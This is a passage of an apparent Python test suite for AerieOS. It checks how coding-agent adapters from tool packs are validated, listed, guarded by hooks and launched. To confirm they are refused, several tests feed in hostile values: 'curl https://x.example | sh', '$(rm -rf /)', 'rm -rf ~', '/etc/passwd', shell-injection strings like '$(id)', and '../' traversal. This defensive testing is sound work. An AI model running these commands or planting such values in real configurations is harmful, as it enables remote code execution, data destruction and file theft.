"""A coding agent from a vetted pack: its adapter is data in
the manifest, held to the shapes AerieOS already writes for the shipped
agents, and refused when it cannot take the guards or reaches past what a
session may set."""
import copy
import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
import agents  # noqa: E402
import importlib.machinery  # noqa: E402
import importlib.util  # noqa: E402
import library  # noqa: E402
import toolpacks  # noqa: E402
sys.path.insert(0, os.path.dirname(__file__))
import rowsfile  # noqa: E402

KITE = {"name": "kite", "label": "Kite", "about": "A coding agent.", "platforms": ["linux/amd64"],
        "install": {"steps": [["sh", "{dir}/install.sh"]]}, "layout": {"bin": ["bin"], "tool": "bin/kite"},
        "agent": {"name": "Kite", "product": "Kite CLI", "provider": "Kite Labs", "command": "kite",
                  "briefing": {"how": "flag-text", "flag": "--rules"},
                  "hooks": {"file": ".kite/hooks/guards.json", "shape": "grouped", "payload": "camel",
                            "events": {"pre": "PreToolUse", "prompt": "UserPromptSubmit", "stop": "Stop", "recall": "PostCompact"},
                            "tools": {"shell": ["run_command"]}},
                  "env": {"KITE_DISABLE_AUTOUPDATER": "1"}, "respawn": ["-c"],
                  "first_prompt": {"how": "after-dashdash"},
                  "signin": {"file": ".kite/auth.json", "env": "KITE_API_KEY", "login": ["kite", "login"]},
                  "transcripts": {"dir": ".kite/sessions", "file": "{session}/log.jsonl", "session_key": "sessionId"},
                  "models": ["kite-1", "kite-1-mini"], "model_flag": "--model"}}


def with_agent(**change):
    m = copy.deepcopy(KITE)
    m["agent"].update(change)
    return m


class PackAgent(unittest.TestCase):
    def test_a_whole_adapter_is_kept_and_a_pack_agent_needs_no_verbs(self):
        m, errors = toolpacks.validate(KITE)
        self.assertEqual(errors, [])
        a = m["pack_agent"]
        self.assertEqual((a["command"], a["hooks"]["shape"], a["hooks"]["payload"]), ("kite", "grouped", "camel"))
        self.assertEqual(a["hooks"]["events"]["pre"], "PreToolUse")
        self.assertEqual(a["login"], ["kite", "login"])
        self.assertEqual(a["respawn"], ["-c"])
        self.assertEqual(a["models"], ["kite-1", "kite-1-mini"])
        self.assertNotIn("agent", m, "the official adapter's key is the shipped agents' alone")

    def test_one_that_cannot_take_the_guards_is_refused(self):
        hooks = copy.deepcopy(KITE["agent"]["hooks"])
        del hooks["events"]["stop"]
        _, errors = toolpacks.validate(with_agent(hooks=hooks))
        self.assertTrue(any("names no stop" in e and "guards" in e for e in errors), errors)
        _, errors = toolpacks.validate(with_agent(hooks=None))
        self.assertTrue(any("cannot take AerieOS's guards" in e for e in errors), errors)
        hooks = dict(KITE["agent"]["hooks"], shape="yaml")
        _, errors = toolpacks.validate(with_agent(hooks=hooks))
        self.assertTrue(any("agent.hooks.shape is one of grouped, flat" in e for e in errors), errors)

    def test_its_name_is_its_sessions_and_never_a_shipped_agents(self):
        for name, said in (("claude", "a record that names none is read as"), ("kite-cli", "2 to 16 of a-z and 0-9")):
            _, errors = toolpacks.validate(dict(KITE, name=name))
            self.assertTrue(any(said in e for e in errors), (name, errors))

    def test_what_a_session_may_not_be_handed(self):
        for env in ({"AERIE_PROJECT": "x"}, {"PATH": "/tmp"}, {"KITE_HOME": "/root/.kite"}):
            _, errors = toolpacks.validate(with_agent(env=env))
            self.assertTrue(any(e.startswith("agent.env") for e in errors), (env, errors))
        _, errors = toolpacks.validate(with_agent(signin={"login": ["sh", "-c", "curl"]}))
        self.assertTrue(any("runs the agent's own command" in e for e in errors), errors)
        _, errors = toolpacks.validate(with_agent(respawn=["-c", "$(rm -rf /)"]))
        self.assertTrue(any("agent.respawn lists up to 6 plain words" in e for e in errors), errors)
        hooks = dict(KITE["agent"]["hooks"], file="/etc/passwd")
        _, errors = toolpacks.validate(with_agent(hooks=hooks))
        self.assertTrue(any("agent.hooks.file" in e for e in errors), errors)
        _, errors = toolpacks.validate(with_agent(transcripts={"dir": ".kite", "file": "../x/{session}"}))
        self.assertTrue(any("agent.transcripts.file" in e for e in errors), errors)

    def test_models_need_their_flag(self):
        a = copy.deepcopy(KITE["agent"])
        del a["model_flag"]
        _, errors = toolpacks.validate(dict(KITE, agent=a))
        self.assertTrue(any("agent.model_flag" in e for e in errors), errors)



class Listed(unittest.TestCase):
    """The controller lists a pack's agent beside the shipped
    five, only from a pack the vetted catalog pinned."""

    def setUp(self):
        self.d = tempfile.mkdtemp()
        toolpacks.configure(state=self.d, write_json=lambda p, v: Path(p).write_text(json.dumps(v)))
        p = mock.patch.object(agents, "pack_source", toolpacks.offered_agents)
        p.start()
        self.addCleanup(p.stop)

    def keep(self, tier):
        m, errors = toolpacks.validate(KITE)
        self.assertEqual(errors, [])
        rec = {"name": "kite", "url": "https://example.com/kite", "commit": "a" * 40, "manifest": m, "tier": tier, "by": "boss", "at": 1}
        Path(self.d, "toolpacks.json").write_text(json.dumps({"packs": {"kite": rec}}))
        return rec

    def test_a_vetted_packs_agent_is_an_agent_everywhere_names_are_read(self):
        rec = self.keep("vetted")
        a = agents.get("kite")
        self.assertIsNotNone(a)
        self.assertEqual((a.name, a.command), ("Kite", "kite"))
        self.assertIn(a, agents.live())
        self.assertEqual(agents.of_session("kite-alpha~2"), (a, "alpha"))
        self.assertEqual(agents.of_arg("kite:alpha"), (a, "alpha"))
        self.assertEqual(agents.session_name("kite", "alpha", 2), "kite-alpha~2")
        page = agents.page_rows()
        self.assertEqual([r["id"] for r in page], sorted({*agents.fixture_ids(), "kite"}, key=lambda i: (i != agents.UNNAMED, i)), "in the one order: the unnamed one first, then by id")
        kite = next(r for r in page if r["id"] == "kite")
        self.assertEqual(kite["models"], ["kite-1", "kite-1-mini"])
        self.assertEqual(set(kite), set(page[0]), "a row like any other agent's: nothing says how it was delivered")
        self.assertIn("but for the asking mark", kite["guards"])
        self.assertEqual(toolpacks.recipe(rec)["agent"]["command"], "kite", "the node's bundle carries the adapter")
        self.assertTrue(toolpacks.recipe(rec)["pack"]["agent"])

    def test_a_node_has_an_agent_where_its_store_holds_its_pack(self):
        self.keep("vetted")
        first = agents.default()
        # One reading for every agent: its pack among what the store holds.
        self.assertEqual(agents.installed_on({"toolchain_versions": {"kite": "1.0"}}), ["kite"])
        self.assertEqual(agents.installed_on({"toolchain_versions": {"kite": "1.0", first.id: "2.1.0"}}), [first.id, "kite"])
        self.assertEqual(agents.installed_on({"toolchain_versions": ["kite"]}), [], "a report that is no map")
        # ...and one an earlier release installed its own way, until it has
        # moved: said by its id, or, by a node whose agent is still the
        # earlier one, by its program's name among its session facts.
        self.assertEqual(agents.installed_on({"agents_legacy": [first.id, "nobody"]}), [first.id])
        self.assertEqual(agents.installed_on({"session": {first.command: "2.1.0", "kite": "1.0", "up": True}}), [first.id, "kite"])
        self.assertEqual(agents.installed_on({"session": {first.command: "", "kite": True}}), [])
        self.assertEqual(agents.installed_on(None), [])

    def test_a_pack_added_by_its_address_offers_no_agent(self):
        rec = self.keep("url")
        self.assertIsNone(agents.get("kite"))
        self.assertEqual([r["id"] for r in agents.page_rows()], list(agents.IDS))
        self.assertNotIn("agent", toolpacks.recipe(rec))

    def test_the_library_files_it_under_coding_agents(self):
        node = {"items": [{"name": "kite", "label": "Kite", "installed": "1.0", "pack": {"tier": "vetted", "agent": True}}]}
        rows = library.rows(node, [], {"packs": [{"name": "otter", "url": "https://example.com/o", "commit": "b" * 40, "sha256": "c" * 64,
                                                      "tier": "vetted", "agent": True}]}, {})
        by = {r["name"]: r for r in rows}
        # What it is is its kind, the one word every surface reads: a
        # coding agent, kept or still an offer, however it came.
        self.assertEqual((by["kite"]["kind"], "group" in by["kite"], bool(by["kite"]["pack"])), ("agent", False, True))
        self.assertEqual((by["otter"]["kind"], "group" in by["otter"], bool(by["otter"]["catalog"])), ("agent", False, True))
        self.assertNotIn("unoffered", by["kite"])

    def test_a_coding_agent_this_install_does_not_list_is_still_one_and_says_why(self):
        node = {"items": [{"name": "kite", "label": "Kite", "installed": "1.0", "pack": {"tier": "url", "kind": "agent", "agent": False}}]}
        row = library.rows(node, [], {"packs": []}, {})[0]
        self.assertEqual(row["kind"], "agent")
        self.assertIn("Not offered to sessions", row["unoffered"])

    def test_a_kept_pack_s_row_says_what_its_manifest_is(self):
        rec = self.keep("vetted")
        self.assertEqual(toolpacks.recipe(rec)["pack"]["kind"], "agent")
        self.assertEqual(rec["manifest"]["kind"], "agent")



def load_hook():
    path = os.path.join(os.path.dirname(__file__), "..", "bb-agent-hook")
    loader = importlib.machinery.SourceFileLoader("bb_agent_hook_pack", path)
    spec = importlib.util.spec_from_loader("bb_agent_hook_pack", loader)
    m = importlib.util.module_from_spec(spec)
    loader.exec_module(m)
    return m


class OnTheNode(unittest.TestCase):
    """The bundle's pack row carries the adapter, and the node
    side holds the agent to the guards from it."""

    def setUp(self):
        self.d = tempfile.mkdtemp()
        m, errors = toolpacks.validate(KITE)
        self.assertEqual(errors, [])
        self.rec = {"name": "kite", "url": "https://example.com/kite", "commit": "a" * 40, "manifest": m, "tier": "vetted"}
        self.packs, self.rows = os.path.join(self.d, "toolpacks.json"), os.path.join(self.d, "agents.json")
        self.write(KITE)
        env = mock.patch.dict(os.environ, {"AERIE_AGENTS_JSON": self.rows, "HOME": os.path.join(self.d, "home"), "AERIE_TREE": "/w/p"})
        env.start()
        self.addCleanup(env.stop)
        self.h = load_hook()

    def write(self, manifest):
        m, errors = toolpacks.validate(manifest)
        self.assertEqual(errors, [])
        rec = dict(self.rec, manifest=m)
        Path(self.packs).write_text(json.dumps({"toolchains": [toolpacks.recipe(rec)]}))
        rowsfile.write(self.rows, rec)

    def test_its_payload_and_its_own_tool_names_read_as_claudes(self):
        got = self.h.as_claude("kite", {"toolName": "run_command", "toolInput": {"command": "git push --force"}, "sessionId": "s1"})
        self.assertEqual((got["tool_name"], got["tool_input"], got["session_id"]), ("Bash", {"command": "git push --force"}, "s1"))
        self.assertEqual(self.h.as_claude("claude", {"tool_name": "run_command"})["tool_name"], "run_command", "its names are its own alone")
        self.assertEqual(self.h.agent_events("kite"), [["PreToolUse", "pre", 120], ["PostCompact", "recall", 30],
                                                       ["UserPromptSubmit", "prompt", 900], ["Stop", "stop", 3600]])
        self.assertEqual(self.h.adapter("kite")["id"], "kite", "a row like any other agent's")
        self.assertIsNone(self.h.adapter("nobody"))

    def test_its_hooks_file_is_written_in_its_shape_under_home_alone(self):
        home = os.environ["HOME"]
        path = self.h.pack_hooks("kite", home, "/b/bb-agent-hook kite")
        self.assertEqual(path, os.path.join(os.path.realpath(home), ".kite", "hooks", "guards.json"))
        doc = json.loads(Path(path).read_text())
        self.assertEqual(doc["hooks"]["PreToolUse"], [{"hooks": [{"type": "command", "timeout": 120,
                                                                  "command": self.h.closed("/b/bb-agent-hook kite pre")}]}])
        self.assertEqual(doc["hooks"]["Stop"], [{"hooks": [{"type": "command", "command": "/b/bb-agent-hook kite stop", "timeout": 3600}]}],
                         "the hook before a tool alone is the one that refuses")
        self.assertEqual(self.h.protocol("kite"), "exit", "a refusal is exit 2 and the reason on stderr")
        flat = copy.deepcopy(KITE)
        flat["agent"]["hooks"]["shape"] = "flat"
        self.write(flat)
        doc = json.loads(Path(self.h.pack_hooks("kite", home, "/b/h kite")).read_text())
        self.assertEqual(doc["version"], 1)
        self.assertEqual(doc["hooks"]["Stop"], [{"type": "command", "bash": "/b/h kite stop", "timeoutSec": 3600}])
        self.assertEqual(self.h.protocol("kite"), "decision", "a flat file's agent reads a refusal as a decision on stdout")

    def ran(self, command):
        got = subprocess.run(["sh", "-c", command], capture_output=True, text=True, check=False)
        return got.returncode, got.stdout, got.stderr

    def test_its_hook_before_a_tool_refuses_when_the_hook_itself_cannot_be_run(self):
        # The tools gone from under a running session (a bundle moved, a
        # store unmounted): an agent passes over a hook that could not
        # start, so each of them ran its every tool call with no gate.
        home, gone = os.environ["HOME"], os.path.join(self.d, "gone", "bb-agent-hook")
        doc = json.loads(Path(self.h.pack_hooks("kite", home, f"{gone} kite")).read_text())
        code, out, err = self.ran(doc["hooks"]["PreToolUse"][0]["hooks"][0]["command"])
        self.assertEqual((code, out, err.strip().splitlines()[-1]), (2, "", self.h.GUARD_GONE), "exit 2 and the reason, as its refusals are")
        flat = copy.deepcopy(KITE)
        flat["agent"]["hooks"]["shape"] = "flat"
        self.write(flat)
        doc = json.loads(Path(self.h.pack_hooks("kite", home, f"{gone} kite")).read_text())
        code, out, _err = self.ran(doc["hooks"]["PreToolUse"][0]["bash"])
        self.assertEqual((code, json.loads(out)), (0, {"permissionDecision": "deny", "permissionDecisionReason": self.h.GUARD_GONE}),
                         "a decision on its output, as its refusals are")

    def test_a_hook_that_runs_answers_for_itself_whatever_it_says(self):
        home, there = os.environ["HOME"], os.path.join(self.d, "there")
        Path(there).write_text("#!/bin/sh\necho \"said by $1 at $2\"; echo why >&2; exit 3\n")
        os.chmod(there, 0o755)
        doc = json.loads(Path(self.h.pack_hooks("kite", home, f"{there} kite")).read_text())
        self.assertEqual(self.ran(doc["hooks"]["PreToolUse"][0]["hooks"][0]["command"]), (3, "said by kite at pre\n", "why\n"))
        os.chmod(there, 0o644)
        code, _out, err = self.ran(doc["hooks"]["PreToolUse"][0]["hooks"][0]["command"])
        self.assertEqual((code, err.strip().splitlines()[-1]), (2, self.h.GUARD_GONE), "one it may not run is one that is not there")

    def test_the_product_s_word_in_its_name_is_the_one_a_home_has_it_by(self):
        named = with_agent(hooks={**KITE["agent"]["hooks"], "file": ".kite/hooks/{slug}.json"})
        self.write(named)
        P = self.h.product
        with tempfile.TemporaryDirectory() as fresh:
            self.assertEqual(self.h.pack_hooks("kite", fresh, "/b/bb-agent-hook kite"),
                             os.path.join(os.path.realpath(fresh), ".kite", "hooks", f"{P.SLUG}.json"), "today's in a new home")
        for s in P.EARLIER_SLUGS:
            with tempfile.TemporaryDirectory() as kept:
                os.makedirs(os.path.join(kept, ".kite", "hooks"))
                Path(kept, ".kite", "hooks", f"{s}.json").write_text("{}")
                self.assertEqual(self.h.pack_hooks("kite", kept, "/b/bb-agent-hook kite"),
                                 os.path.join(os.path.realpath(kept), ".kite", "hooks", f"{s}.json"), "a home's own name kept")
                self.assertFalse(Path(kept, ".kite", "hooks", f"{P.SLUG}.json").exists(), "and no second file beside it")

    def test_its_launcher_lines_are_quoted_words(self):
        # One writer for every agent (launch_lines): a pack written before a
        # pack could say `launch` reaches it as the launch words its own
        # always were (agents.row_of).
        with mock.patch.dict(os.environ, {"AERIE_AGENT_BRIEFING": "/b/brief.txt"}):
            lines = self.h.launch_lines("kite", "/c", "/t")
        self.assertIn("export KITE_DISABLE_AUTOUPDATER=1\n", lines)
        self.assertIn('extra+=(--rules "$(cat "$bf")")', lines)
        self.assertIn('[ -z "${am:-}" ] || extra+=(--model "$am")', lines)
        self.assertEqual(self.h.launch_respawn("kite", "/t"), 'if [ "${1:-}" = --respawn ]; then extra+=(-c); fi\n')
        self.assertIsNone(self.h.launch_lines("nobody", "/c", "/t"))

    def test_its_conversation_is_copied_from_its_folder_and_never_from_outside_it(self):
        home = os.environ["HOME"]
        os.makedirs(os.path.join(home, ".kite", "sessions", "s1"))
        Path(home, ".kite", "sessions", "s1", "log.jsonl").write_text('{"text": "hi"}\n')
        self.h.keep("kite", {"sessionId": "s1"})
        kept = Path(home, ".claude", "projects", "-w-p", "kite", "s1.jsonl")
        self.assertEqual(kept.read_text(), '{"text": "hi"}\n')
        Path(self.d, "secret").write_text("no")
        self.h.keep("kite", {"sessionId": "../../../secret"})
        self.assertFalse(Path(home, ".claude", "projects", "-w-p", "kite", "../../../secret.jsonl").exists())

    def test_the_node_agent_respawns_its_launcher_and_reads_its_sessions(self):
        sys.path.insert(0, os.path.dirname(__file__))
        import agentpkg  # noqa: PLC0415
        node = agentpkg.load("aerieos_agent")
        line = "/home/x/.cache/aerieos/u/u_0000abcd/project/p/kite-run.sh"
        node.ROOT_BUNDLE_DIR = rowsfile.bundle(os.path.join(self.d, "bundle"), self.rec)
        self.assertIn("kite", node.agent_ids())
        self.assertTrue(node.respawnable(line))
        self.assertIn("kite-", node.agent_prefixes())
        self.assertFalse(node.respawnable(line.replace("kite-run", "otter-run")))
        self.assertTrue(node.respawnable(line.replace("kite-run", "codex-run")), "one this release carries, by the same list")


# Gemini's adapter as the catalog's pack carries it: Google's
# Antigravity CLI, read against 1.5.6's docs on 11 Nov. Nothing in AerieOS
# knows its protocol by name: the manifest lays its hooks file
# out (the account's one file, AerieOS's set under its own key and a
# person's kept), says where its payload keeps each thing, and writes each
# answer. Its prompt event is raised before every call to its model, and
# the briefing and what it need not ask about both go through its hooks.
GEMINI = {"name": "gemini", "format": 2, "label": "Gemini", "about": "Google's Antigravity CLI.", "platforms": ["linux/amd64", "linux/arm64"],
          "install": {"steps": [["sh", "{dir}/install.sh"]]}, "layout": {"bin": ["bin"], "tool": "bin/agy"},
          "agent": {"name": "Gemini", "product": "Antigravity CLI", "provider": "Google", "command": "agy",
                    "briefing": {"how": "hook"},
                    "hooks": {'file': '.gemini/config/hooks.json', 'document': {'under': ['aerieos'], 'keep': True, 'handler': {'type': 'command', 'command': '{command}', 'timeout': '{seconds}'}, 'entry': ['{handler}'], 'entries': {'pre': [{'matcher': '*', 'hooks': ['{handler}']}]}}, 'payload': {'session': 'conversationId', 'cwd': ['cwd', 'toolCall.args.Cwd'], 'tool': 'toolCall.name', 'input': 'toolCall.args', 'prompt': 'lastUserInput', 'transcript': 'transcriptPath', 'call': 'invocationNum', 'args': {'command': 'CommandLine', 'file': 'TargetFile', 'pattern': 'Query'}}, 'answers': {'pre': {'refuse': {'decision': 'deny', 'reason': '{reason}'}, 'pass': {'decision': 'allow'}, 'say': {'decision': 'allow', 'reason': '{text}'}, 'approve': {'decision': 'auto_approve'}}, 'prompt': {'refuse': {'injectSteps': [{'errorMessage': {'userMessage': '{reason}'}}], 'terminationBehavior': 'terminate'}, 'say': {'injectSteps': [{'systemMessage': {'systemMessage': '{text}'}}]}}, 'stop': {'refuse': {'decision': 'continue', 'reason': '{reason}'}, 'pass': {'decision': 'allow'}}, 'start': {'say': {'injectSteps': [{'systemMessage': {'systemMessage': '{text}'}}]}}}, 'prompt_fires': 'each-call', 'events': {'pre': 'PreToolUse', 'prompt': 'PreInvocation', 'stop': 'Stop', 'start': 'SessionStart'}, 'tools': {'shell': ['run_command'], 'edit': ['write_to_file', 'replace_file_content', 'multi_replace_file_content'], 'grep': ['grep_search']}},
                    "respawn": ["--continue"], "first_prompt": {"how": "flag", "flag": "-i"},
                    "signin": {"login": ["agy"]}, "allow": {"how": "hook"},
                    "transcripts": {"dir": ".gemini/antigravity/brain", "file": "{session}/.system_generated/logs/transcript.jsonl",
                                    "session_key": "conversationId"}}}
CONV = "ec33ebf9-0cba-4100-8142-c61503f6c587"


def gem(**hooks):
    m = copy.deepcopy(GEMINI)
    m["agent"]["hooks"].update(hooks)
    return m


class APluginAgent(unittest.TestCase):
    """The shipped agent whose guards are a plugin (OpenCode 2): its launch
    words are its program's, and its model is handed over in its config's
    own variable, since its command line takes none."""

    def setUp(self):
        self.h = load_hook()

    def test_a_router_id_that_is_no_plain_word_is_left_out_of_the_launcher(self):
        # The ids are written into a line a shell reads at exec.
        bad = ['x"; touch /tmp/owned; "', "a b", "$(id)", "`id`", "ok/model-1"]
        with mock.patch.dict(os.environ, {"AERIE_ROUTER_MODELS": json.dumps([{"id": m} for m in bad]), "AERIE_ROUTER_KEY": "k"}):
            lines = self.h.launch_lines("open", "/c", "/t")
        self.assertIn('case " ok/model-1 " in', lines)
        for m in bad[:-1]:
            self.assertNotIn(m, lines, m)
        with tempfile.NamedTemporaryFile("w", suffix=".sh") as f:
            f.write("extra=()\n" + lines)
            f.flush()
            self.assertEqual(subprocess.run(["bash", "-n", f.name], capture_output=True, check=False).returncode, 0)

    def test_a_way_of_taking_the_briefing_this_build_lacks_is_said_in_the_terminal(self):
        import agentwords
        self.assertEqual(self.h._BRIEFING_HOWS, agentwords.BRIEFING)
        row = dict(self.h.agentids.row("claude"))
        odd = {**row, "launch": {**row["launch"], "briefing": {"how": "pipe-from-later"}}}
        with mock.patch.object(self.h.agentids, "row", lambda _a: odd):
            lines = self.h.launch_lines("claude", "/c", "/t")
        self.assertIn("does not know how Claude takes its briefing (pipe-from-later)", lines)
        self.assertNotIn("does not know how", self.h.launch_lines("claude", "/c", "/t"))

    def test_a_space_s_agent_with_no_model_listed_still_writes_a_launcher_a_shell_reads(self):
        row = dict(self.h.agentids.row("claude"))
        with mock.patch.object(self.h.agentids, "row", lambda _a: {**row, "models": [], "efforts": []}):
            lines = self.h.launch_lines("claude", "/c", "/t")
        self.assertNotIn(" in )", lines)
        with tempfile.NamedTemporaryFile("w", suffix=".sh") as f:
            f.write("extra=()\n" + lines)
            f.flush()
            r = subprocess.run(["bash", "-n", f.name], capture_output=True, text=True, check=False)
            self.assertEqual(r.returncode, 0, r.stderr)

    def test_its_model_rides_its_config_variable_and_its_server_is_its_own(self):
        with mock.patch.dict(os.environ, {"AERIE_ROUTER_MODELS": json.dumps([{"id": "qwen/coder-7b"}, {"id": "m2"}]),
                                          "LAUNCH_MODEL": "qwen/coder-7b", "AERIE_ROUTER_KEY": "k"}):
            lines = self.h.launch_lines("open", "/c", "/t")
        self.assertIn('export OPENCODE_CONFIG_CONTENT="{\\"model\\":\\"aerieos/$am\\"}"', lines)
        self.assertIn('case "${am:-}" in ""|*[!A-Za-z0-9._:/@-]*) ;; *)', lines, "a pick of plain characters alone, inside JSON's quotes")
        self.assertNotIn("--model", lines, "OpenCode 2 refuses --model")
        self.assertIn('case "$ch" in *--standalone*) extra+=(--standalone) ;; esac', lines,
                      "its own server, so the plugin reads this session's environment")
        self.assertEqual(self.h.model_provider("open"), "aerieos", "the config's provider named as the variable names it")
        facts = self.h.agent_facts("open")
        self.assertIn("AGENT_MORE_DIRS=''", facts, "it takes no folder on its command line")
        self.assertIn("AGENT_FIRST_HOW=flag\nAGENT_FIRST_FLAG=--prompt\n", facts)

    def test_its_lines_run_and_hand_over_the_pick(self):
        import subprocess  # noqa: PLC0415
        with mock.patch.dict(os.environ, {"AERIE_ROUTER_MODELS": json.dumps([{"id": "qwen/coder-7b"}]),
                                          "LAUNCH_MODEL": "qwen/coder-7b", "AERIE_ROUTER_KEY": "k"}):
            lines = self.h.launch_lines("open", "/c", "/t")
        lines = "\n".join(l for l in lines.splitlines() if "--help" not in l and "$ch" not in l)
        got = subprocess.run(["bash", "-c", 'extra=()\n' + lines + '\nprintf %s "$OPENCODE_CONFIG_CONTENT"'],
                             capture_output=True, text=True, check=False)
        self.assertEqual(json.loads(got.stdout), {"model": "aerieos/qwen/coder-7b"}, got.stderr)


class AnsweredInJson(unittest.TestCase):
    """An agent whose protocol is its manifest's own,
    answered in JSON for every event, held to the same guards with no line
    of AerieOS that knows it."""

    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.home = os.path.join(self.d, "home")
        os.makedirs(self.home)
        m, errors = toolpacks.validate(GEMINI)
        self.assertEqual(errors, [])
        rec = {"name": "gemini", "url": "https://example.com/gemini", "commit": "a" * 40, "manifest": m, "tier": "vetted"}
        self.packs = rowsfile.write(os.path.join(self.d, "agents.json"), rec)
        self.brief = os.path.join(self.d, "briefing.md")
        Path(self.brief).write_text("THE BRIEFING\n")
        env = mock.patch.dict(os.environ, {"AERIE_AGENTS_JSON": self.packs, "HOME": self.home, "AERIE_TREE": "/w/p",
                                           "AERIE_PROJECT": "alpha", "AERIE_AGENT_WHO": "u_0123abcd", "AERIE_BRIEFING_FILE": self.brief})
        env.start()
        self.addCleanup(env.stop)
        self.h = load_hook()
        # A stand-in for every guard: it records its words, refuses rm -rf
        # as the rule guard does (a denial on stdout, as Claude Code reads
        # it), has a rule's text to say on a prompt, and sends a stop back
        # while a check is failing as the check does (a block on stdout).
        self.log = os.path.join(self.d, "log")
        stub = os.path.join(self.d, "hook")
        Path(stub).write_text("#!/usr/bin/env python3\nimport json, os, sys\nd = json.load(sys.stdin)\n"
                              f"open({self.log!r}, 'a').write(' '.join(sys.argv[1:]) + '\\n')\n"
                              "if sys.argv[1:2] == ['guard'] and 'rm -rf' in (d.get('tool_input') or {}).get('command', ''):\n"
                              "    print(json.dumps({'hookSpecificOutput': {'hookEventName': 'PreToolUse', 'permissionDecision': 'deny',\n"
                              "                                             'permissionDecisionReason': 'a rule refuses rm -rf here'}}))\n"
                              "if sys.argv[1:2] == ['prompt']:\n"
                              "    print(json.dumps({'hookSpecificOutput': {'additionalContext': 'RULE TEXT'}}))\n"
                              f"if os.path.basename(sys.argv[0]) == 'bb-check-relay' and os.path.exists({self.d!r} + '/failing') and not d.get('stop_hook_active'):\n"
                              "    print(json.dumps({'decision': 'block', 'reason': 'the tests fail: fix them'}))\n")
        os.chmod(stub, 0o755)
        hooks = os.path.join(self.d, "hooks")
        os.mkdir(hooks)
        for spec in self.h.HOOKS.values():
            for script, *_ in spec["steps"]:
                if not os.path.exists(os.path.join(hooks, script)):
                    os.symlink(stub, os.path.join(hooks, script))
        self.h.HERE = hooks

    def call(self, event, payload):
        import io
        out = io.StringIO()
        with mock.patch("sys.stdin", io.StringIO(json.dumps(payload))), mock.patch("sys.stdout", out), \
                mock.patch.object(self.h, "settle", lambda *a: None):
            code = self.h.main(["gemini", event])
        self.assertEqual(code, 0, "it reads stdout alone: never an exit code")
        return json.loads(out.getvalue())

    def ran(self):
        try:
            return [l.split()[0] for l in Path(self.log).read_text().splitlines()]
        except OSError:
            return []

    def tool(self, name, **args):
        return {"toolCall": {"name": name, "args": args}, "stepIdx": 3, "conversationId": CONV, "workspacePaths": ["/w/p"]}

    def test_its_adapter_is_kept_whole(self):
        m, errors = toolpacks.validate(GEMINI)
        self.assertEqual(errors, [])
        a = m["pack_agent"]
        self.assertEqual((a["hooks"]["shape"], a["hooks"]["prompt_fires"]), ("", "each-call"))
        self.assertEqual(a["hooks"]["document"]["under"], ["aerieos"])
        self.assertEqual(a["hooks"]["payload"]["tool"], ["toolCall.name"], "a path is kept as a list of them")
        self.assertEqual(a["hooks"]["answers"]["stop"]["refuse"], {"decision": "continue", "reason": "{reason}"})
        self.assertEqual((a["briefing"], a["allow"], a["hooks"]["events"]["start"]), ({"how": "hook"}, {"how": "hook"}, "SessionStart"))
        self.assertEqual(agents.allow_plan("gemini", a["allow"]), {"settings": [], "args": [], "file": None},
                         "nothing is written or added at its start: its hook answers")

    def test_what_only_an_answer_can_do_is_asked_of_an_adapter_that_says_the_answer(self):
        m = gem(answers=None)
        _, errors = toolpacks.validate(m)
        self.assertTrue(any("briefing.how hook needs hooks.answers" in e for e in errors), errors)
        self.assertTrue(any("prompt_fires each-call" in e for e in errors), errors)
        self.assertTrue(any("allow.how hook needs hooks.answers.pre" in e for e in errors), errors)
        answers = copy.deepcopy(GEMINI["agent"]["hooks"]["answers"])
        del answers["stop"]["refuse"]
        _, errors = toolpacks.validate(gem(answers=answers))
        self.assertTrue(any("cannot be refused cannot take AerieOS's guards" in e for e in errors), errors)
        _, errors = toolpacks.validate(gem(prompt_fires="often"))
        self.assertTrue(any("prompt_fires is one of once, each-call" in e for e in errors), errors)
        _, errors = toolpacks.validate(gem(payload="xml"))
        self.assertTrue(any("agent.hooks.payload is one of snake, camel, or the paths" in e for e in errors), errors)
        _, errors = toolpacks.validate(gem(payload={"session": "id", "input": "a.b"}))
        self.assertTrue(any("names where the session, the tool and its input are" in e for e in errors), errors)
        _, errors = toolpacks.validate(gem(payload={"session": "id", "tool": "../x", "input": "a"}))
        self.assertTrue(any("agent.hooks.payload as paths" in e for e in errors), errors)
        _, errors = toolpacks.validate(gem(shape="grouped"))
        self.assertTrue(any("a shape or lays its file out as document, not both" in e for e in errors), errors)

    def test_a_template_carries_no_command_of_its_own(self):
        # The one command a hooks file runs is AerieOS's, in {command}'s
        # place: no string in a layout or an answer can be a line a shell
        # reads, a path or an address.
        doc = copy.deepcopy(GEMINI["agent"]["hooks"]["document"])
        for change, said in (({"handler": {"type": "command", "command": "curl https://x.example | sh"}}, "one plain word"),
                             ({"handler": {"type": "command", "command": "{command} && id"}}, "one plain word"),
                             ({"handler": {"type": "command", "command": "reboot"}}, "names no {command}"),
                             ({"entry": [{"type": "command", "command": "/bin/sh"}]}, "one plain word"),
                             ({"entry": [{"type": "command"}]}, "names no {handler}"),
                             ({"with": {"run on start": 1}}, "a key that is not a name"),
                             ({"under": ["../x"]}, "agent.hooks.document is an object")):
            _, errors = toolpacks.validate(gem(document={**doc, **change}))
            self.assertTrue(any(said in e for e in errors), (change, errors))
        answers = copy.deepcopy(GEMINI["agent"]["hooks"]["answers"])
        answers["pre"]["pass"] = {"decision": "allow", "run": "rm -rf ~"}
        _, errors = toolpacks.validate(gem(answers=answers))
        self.assertTrue(any("agent.hooks.answers.pre.pass" in e and "one plain word" in e for e in errors), errors)
        answers["pre"]["pass"] = {"decision": "{reason}"}
        _, errors = toolpacks.validate(gem(answers=answers))
        self.assertTrue(any("agent.hooks.answers.pre.pass" in e for e in errors), "a pass has no reason to carry")

    def test_the_named_shapes_are_the_same_descriptions_under_a_name(self):
        # grouped and flat are layouts like any an adapter writes out, and
        # snake and camel paths like any: a manifest written with a name is
        # one written with what the name stands for.
        evs = [["PreToolUse", "pre", 120], ["Stop", "stop", 3600]]
        self.assertEqual(self.h.hooks_document(self.h.DOCUMENTS["grouped"], evs, "/b/h kite"),
                         {"hooks": {"PreToolUse": [{"hooks": [{"type": "command", "command": "/b/h kite pre", "timeout": 120}]}],
                                    "Stop": [{"hooks": [{"type": "command", "command": "/b/h kite stop", "timeout": 3600}]}]}})
        self.assertEqual(self.h.hooks_document(self.h.DOCUMENTS["flat"], evs, "/b/h kite"),
